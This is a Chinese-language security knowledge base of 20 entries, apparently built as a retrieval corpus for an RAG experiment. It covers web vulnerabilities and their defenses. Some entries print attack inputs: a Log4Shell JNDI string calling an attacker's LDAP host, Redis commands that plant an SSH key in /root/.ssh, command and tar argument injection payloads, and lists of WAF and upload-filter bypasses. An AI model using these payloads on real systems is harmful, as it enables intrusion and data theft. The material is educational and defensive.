# 安全知识库（M3 测试语料）

> **用途**：M3 RAG 实验的检索语料。
> **设计原则**：**故意全部选用 M1 训练集里没有的概念**，这样才能验证 RAG 真的在起作用。
>
> 每条知识用 `## [编号] 标题` 分割，方便切块检索。
> 一共 20 条，覆盖 5 个实测基线里答错的概念 + 15 个相关知识点。

---

## [K01] 原型链污染

原型链污染是 JavaScript 特有的漏洞。JavaScript 中每个对象都有一个 `__proto__` 属性指向其原型。攻击者通过构造 `__proto__` 或 `constructor.prototype` 键的输入，修改 Object.prototype，从而使**所有对象**都继承被污染的属性。

典型场景：应用用 `lodash.merge` 或 `$.extend(true, {}, userInput)` 做深拷贝，攻击者提交 `{"__proto__": {"isAdmin": true}}`，之后所有对象都带上 `isAdmin: true`。

防御要点：（1）禁止合并用户可控的键，尤其过滤 `__proto__`、`constructor`、`prototype`；（2）用 `Object.create(null)` 创建无原型的对象；（3）用 `JSON.parse` 而非 `eval`；（4）Node.js 可用 `--disable-proto` 或 `Object.freeze(Object.prototype)`。

---

## [K02] Log4j2 漏洞（Log4Shell）

CVE-2021-44228，2021 年 12 月爆出，危害极大。核心是 Log4j2 的 **JNDI 查找功能**：当日志内容包含 `${jndi:ldap://攻击者服务器/x}` 时，Log4j2 会主动发起 LDAP 请求，加载远程恶意类并执行。

**触发条件极低**：只要有地方记录用户输入（如 User-Agent、用户名、搜索关键词）就可能触发，包括日志本身。

攻击者通常在 LDAP 服务端返回一个恶意 class 文件，实现远程代码执行。

防御：（1）升级到 2.17.0 以上；（2）设置 `log4j2.formatMsgNoLookups=true`；（3）移除 `JndiLookup` 类；（4）限制出站连接。

---

## [K03] DNS 重绑定

DNS 重绑定（DNS Rebinding）是一种绕过同源策略的攻击。

**原理**：攻击者控制一个域名，并设置**极短的 TTL**（如 0 秒）。第一次解析返回攻击者的 IP，让浏览器加载恶意页面；随后攻击者把域名的 DNS 改成受害者内网 IP（如 192.168.1.1），由于浏览器认为"还是同一个域名"，同源策略失效，攻击者脚本就能读取内网服务响应。

**用途**：攻击内网设备（路由器管理页、Redis、Elasticsearch）、云元数据地址 169.254.169.254。

防御：服务端校验 `Host` 头，拒绝非预期域名；内网服务加认证；限制 DNS 的 TTL 下限。

---

## [K04] 子域名接管

子域名接管（Subdomain Takeover）是指一个子域名指向了某个第三方服务（如 GitHub Pages、S3、Heroku、Shopify），**但该第三方资源已被删除或释放**，攻击者抢注同名资源，从而控制这个子域名。

**典型特征**：
- CNAME 记录指向已失效的服务（如 `xxx.github.io` 但仓库已删）
- 页面显示服务的默认错误页（"There isn't a GitHub Pages site here"）

**危害**：子域名继承了主域名的 Cookie 作用域，可用于钓鱼、XSS、窃取 Cookie、绕过 CSP。

检测：枚举子域名 → 检查 CNAME/JNDI → 访问看是否有服务默认错误页。

防御：清理不用的 DNS 记录；解绑服务前先删 DNS 记录，顺序不能反。

---

## [K05] HSTS（HTTP 严格传输安全）

HSTS（HTTP Strict Transport Security）是一个响应头：

```
Strict-Transport-Security: max-age=31536000; includeSubDomains; preload
```

**作用**：告诉浏览器"这个域名以后只能用 HTTPS 访问"，有效期 `max-age` 秒。浏览器记住后，后续所有 HTTP 请求会自动转成 HTTPS，且**不允许用户点击"继续访问"跳过警告**。

**能防住什么**：SSL 剥离攻击（把 HTTPS 降级成 HTTP 中间人）。

**关键字段**：
- `max-age`：生效时长
- `includeSubDomains`：对所有子域名生效
- `preload`：可申请加入浏览器内置列表（首次访问前就保护）

**注意**：一旦设了长 max-age，回滚非常麻烦。上线前要充分测试。

---

## [K06] CSP（内容安全策略）

CSP 通过响应头或 meta 标签限制页面能加载哪些资源：

```
Content-Security-Policy: default-src 'self'; script-src 'self' https://cdn.example.com
```

**核心作用**：**即使 XSS 注入了脚本，CSP 也能阻止它执行**（因为脚本源不在白名单里）。

**关键指令**：
- `default-src`：默认源
- `script-src`：脚本源
- `style-src`：样式源
- `frame-ancestors`：防止被嵌入 iframe（防点击劫持）

**常见误区**：
- 用 `unsafe-inline` 等于没防 XSS
- `script-src *` 等于白设
- 只设 `default-src` 而没设具体指令时，某些浏览器会有兼容问题

**部署建议**：先用 `Content-Security-Policy-Report-Only` 观察，再正式启用。

---

## [K07] CSRF 与 CSRF Token

CSRF（跨站请求伪造）利用"浏览器会自动带 Cookie"这一点，让已登录用户在不知情的情况下发出请求。

**CSRF Token 的机制**：
1. 服务端生成随机 token，存在 session 里
2. 页面表单里带上这个 token
3. 提交时服务端比对 token 和 session 里的是否一致
4. 攻击者拿不到 token（同源策略阻止他读页面），所以伪造失败

**现代替代方案**：
- `SameSite=Lax` Cookie（默认值，能防大部分 CSRF）
- 校验 `Origin` / `Referer` 头
- 自定义请求头（如 `X-Requested-With`）

**注意**：`SameSite=None` 必须配 `Secure`，否则浏览器会拒绝。

---

## [K08] SameSite Cookie 属性

`SameSite` 控制 Cookie 在跨站请求时是否发送：

| 值 | 行为 |
|---|---|
| `Strict` | 完全禁止跨站携带 |
| `Lax` | 顶级导航的 GET 请求可以携带（默认值） |
| `None` | 允许跨站携带，**必须同时设 `Secure`** |

**为什么 `Lax` 是默认值**：它在"安全性"和"可用性"之间平衡——用户从外站点链接过来，Cookie 还能带上，不至于被登出。

**典型陷阱**：
- 设了 `SameSite=None` 但没设 `Secure`，浏览器直接丢弃 Cookie
- 用 `Lax` 但仍需要跨站 POST（如 OAuth 回调），会失败
- 老浏览器（iOS 12 / Chrome 66 之前）不支持，需要降级方案

---

## [K09] HTTP 安全响应头全套

除了 CSP 和 HSTS，还有几个常被忽略的：

| 响应头 | 作用 |
|---|---|
| `X-Content-Type-Options: nosniff` | 禁止浏览器猜 MIME 类型（防 MIME 混淆攻击） |
| `X-Frame-Options: DENY` | 禁止被 iframe 嵌入（防点击劫持，已被 CSP frame-ancestors 取代） |
| `Referrer-Policy: no-referrer` | 控制 Referer 泄露 |
| `Permissions-Policy` | 限制摄像头、麦克风、地理位置等权限 |

**部署检查**：可以用 securityheaders.com 扫一遍。

---

## [K10] OAuth 2.0 安全要点

OAuth 2.0 是授权框架，不是认证协议。

**核心角色**：资源所有者、客户端、授权服务器、资源服务器。

**常见漏洞**：
1. **redirect_uri 校验不严**：攻击者把回调地址改成自己的，拿到授权码。**必须精确匹配白名单**。
2. **state 参数缺失**：无法防 CSRF，攻击者可以伪造回调。**必须随机生成并校验**。
3. **授权码泄露**：授权码应一次性、短有效期、绑定 client。
4. **scope 提升**：申请比实际需要更大的权限。

**PKCE**：公共客户端（APP、SPA）必须用 PKCE（`code_challenge` / `code_verifier`），防止授权码被截获。

---

## [K11] JWT 的 alg=none 攻击

JWT 头部有个 `alg` 字段声明签名算法。如果服务端**信任了这个字段**而没有白名单限制，攻击者可以改成：

```json
{"alg": "none", "typ": "JWT"}
```

然后把签名部分**完全删掉**（保留末尾的点）。如果服务端支持 `none` 算法，就会认为"不需要验签"，直接放行被篡改的 payload。

**防御**：服务端**固定**期望的算法（如只接受 RS256），**不读**头部里的 alg。

**同类问题：RS256 → HS256 混淆**
服务端用 RSA 公钥验 RS256 签名。攻击者把 alg 改成 HS256，用**公钥**当 HMAC 密钥签名。如果服务端不检查算法，就会用公钥验 HMAC，攻击成功。

---

## [K12] SQL 注入的 WAF 绕过思路

WAF 不是万能防线，常见绕过思路（**仅限授权测试**）：

| 手法 | 例子 |
|---|---|
| 大小写混写 | `SeLeCt` |
| 内联注释 | `/*!50000 select*/` |
| 等价函数替换 | `substr` → `mid`、`substring` |
| 编码 | URL 编码、Unicode、十六进制 |
| 分块传输 | Transfer-Encoding: chunked |
| 参数污染 | `id=1&id=2` |
| 空白替换 | `/**/`、`%0a`、`%09` |

**根本结论**：**WAF 只能降低攻击面，不能替代参数化查询。**

---

## [K13] Redis 未授权访问的危害

Redis 默认端口 6379，如果暴露在公网且没设密码，攻击者可以：

1. **写 SSH 公钥**：`SET x "\n\nssh-rsa AAAA...\n\n"`，然后 `CONFIG SET dir /root/.ssh` + `CONFIG SET dbfilename authorized_keys` + `SAVE`，直接拿到 root 权限。
2. **写 crontab**：同理写入定时任务，反弹 shell。
3. **写 Webshell**：如果知道 Web 目录路径。
4. **主从复制 RCE**：用 `SLAVEOF` 让 Redis 从攻击者的恶意服务同步，加载恶意模块。

**防御**：
- 不暴露公网（绑定 127.0.0.1）
- 设强密码（`requirepass`）
- `rename-command` 禁用 `CONFIG`、`FLUSHALL` 等危险命令
- 用非 root 用户运行

---

## [K14] 文件上传漏洞的完整防御

**漏洞成因**：只查后缀名，或者只查前端。

**绕过手法**：
- 改后缀：`.php` → `.php5`、`.phtml`、`.php.`
- 改 MIME：Content-Type 改成 `image/jpeg`
- 文件头伪造：加 `GIF89a` 前缀
- 00 截断（PHP < 5.3.4）
- 竞争条件（上传后删除前访问）

**完整防御**：
1. **白名单**允许的扩展名（不是黑名单）
2. **校验文件内容**（Magic Number，不只看 MIME）
3. **重命名**文件（用随机 UUID，不保留原文件名）
4. **存储目录不可执行**（Nginx 配 `location ~ \.php$ { deny all; }`）
5. **限制大小和类型**
6. **存到独立域名或对象存储**（即使执行也不影响主站）

---

## [K15] SSRF 的完整防御

SSRF 让服务器替攻击者发请求，可用于探测内网、读云元数据。

**防御要点**：
1. **白名单**：只允许访问明确的域名/IP
2. **禁内网段**：127.0.0.0/8、10.0.0.0/8、172.16.0.0/12、192.168.0.0/16、169.254.0.0/16
3. **禁协议**：`file://`、`gopher://`、`dict://`、`ftp://`
4. **禁重定向**：或者每次重定向后重新校验
5. **DNS 解析后校验 IP**：防止 DNS 重绑定（见 K03）
6. **云环境**：显式拒绝 `169.254.169.254`，或启用元数据服务的 IMDSv2（需要 token）

**注意**：URL 解析库的行为差异可能导致绕过（如 `http://127.0.0.1@evil.com` 实际访问 evil.com）。

---

## [K16] 越权漏洞的分类与测试

**水平越权**：A 用户访问 B 用户的数据。比如把 `/api/order/123` 改成 `/api/order/124`。

**垂直越权**：普通用户执行管理员操作。比如普通用户访问 `/admin/deleteUser`。

**测试方法**：
1. 准备两个同级账号，互相访问对方资源
2. 用低权限账号访问高权限接口
3. 抓包改 ID、改 role 字段
4. 检查前端隐藏的接口（JS 里搜 `/admin`、`/internal`）

**防御**：服务端每次访问都要校验"这个资源是否属于当前用户"，不能只校验"是否登录"。

---

## [K17] 命令注入与参数注入

**命令注入**：应用把用户输入拼进 shell 命令。

```php
// 危险
system("ping -c 4 " . $_GET['host']);
// 攻击者输入：127.0.0.1; cat /etc/passwd
```

**参数注入**：不是直接执行命令，而是往命令参数里塞额外选项。

```bash
# 正常：tar czf backup.tar.gz $FILE
# 攻击者传：--checkpoint-action=exec=sh shell.sh
```

**防御**：
- 用**参数数组**而非字符串拼接（`subprocess.run([...])`）
- 白名单校验
- 用库函数替代 shell（如 `IPAddress` 库验证 IP）

---

## [K18] 弱口令与暴力破解防护

**弱口令**是最常见也最致命的漏洞。很多大事故都是从 `admin/123456` 开始的。

**检测方式**：字典攻击（hydra、medusa）、在线爆破（Burp Intruder）。

**防护措施**：
1. **强制密码复杂度**（长度 ≥ 12，混合字符）
2. **登录失败锁定**（N 次失败后锁定或加验证码）
3. **限流**（IP 级别 + 账号级别）
4. **多因素认证（MFA）**
5. **检测撞库**（一个 IP 尝试多个账号）
6. **密码不为明文存储**（bcrypt / argon2）

---

## [K19] 敏感信息泄露的常见位置

**开发阶段最容易忽略的地方**：

| 位置 | 例子 |
|---|---|
| 前端 JS | 硬编码的 API key、内部接口地址 |
| 源码注释 | `// TODO: 删除这里的测试账号 admin/admin` |
| 报错页面 | 数据库路径、框架版本、SQL 语句 |
| 备份文件 | `www.zip`、`.git/config`、`.svn/entries` |
| 目录列表 | Nginx autoindex 开着 |
| HTTP 头 | `Server: nginx/1.18.0`（版本泄露） |
| Git 泄露 | `.git/HEAD` 可直接访问 |

**检测**：`dirsearch` 扫常见备份文件；看 `/.git/config`；检查响应头。

---

## [K20] 供应链攻击

**定义**：攻击第三方依赖、构建工具、分发渠道，从而影响所有使用者。

**典型案例**：
- **SolarWinds（2020）**：攻击者入侵构建服务器，在官方更新包里植入后门，18000 个客户中招。
- **event-stream（2018）**：npm 包被转手给恶意维护者，植入针对比特币钱包的代码。
- **xz-utils（2024）**：攻击者用两年时间混进维护者团队，植入后门 SSH 认证。

**防御**：
1. **锁定依赖版本**（`package-lock.json`、`requirements.txt` 带 hash）
2. **定期扫描漏洞**（`npm audit`、`pip-audit`、Trivy）
3. **审查新依赖**（看维护者、star、更新频率）
4. **关注 SBOM**（软件物料清单）
5. **构建环境隔离**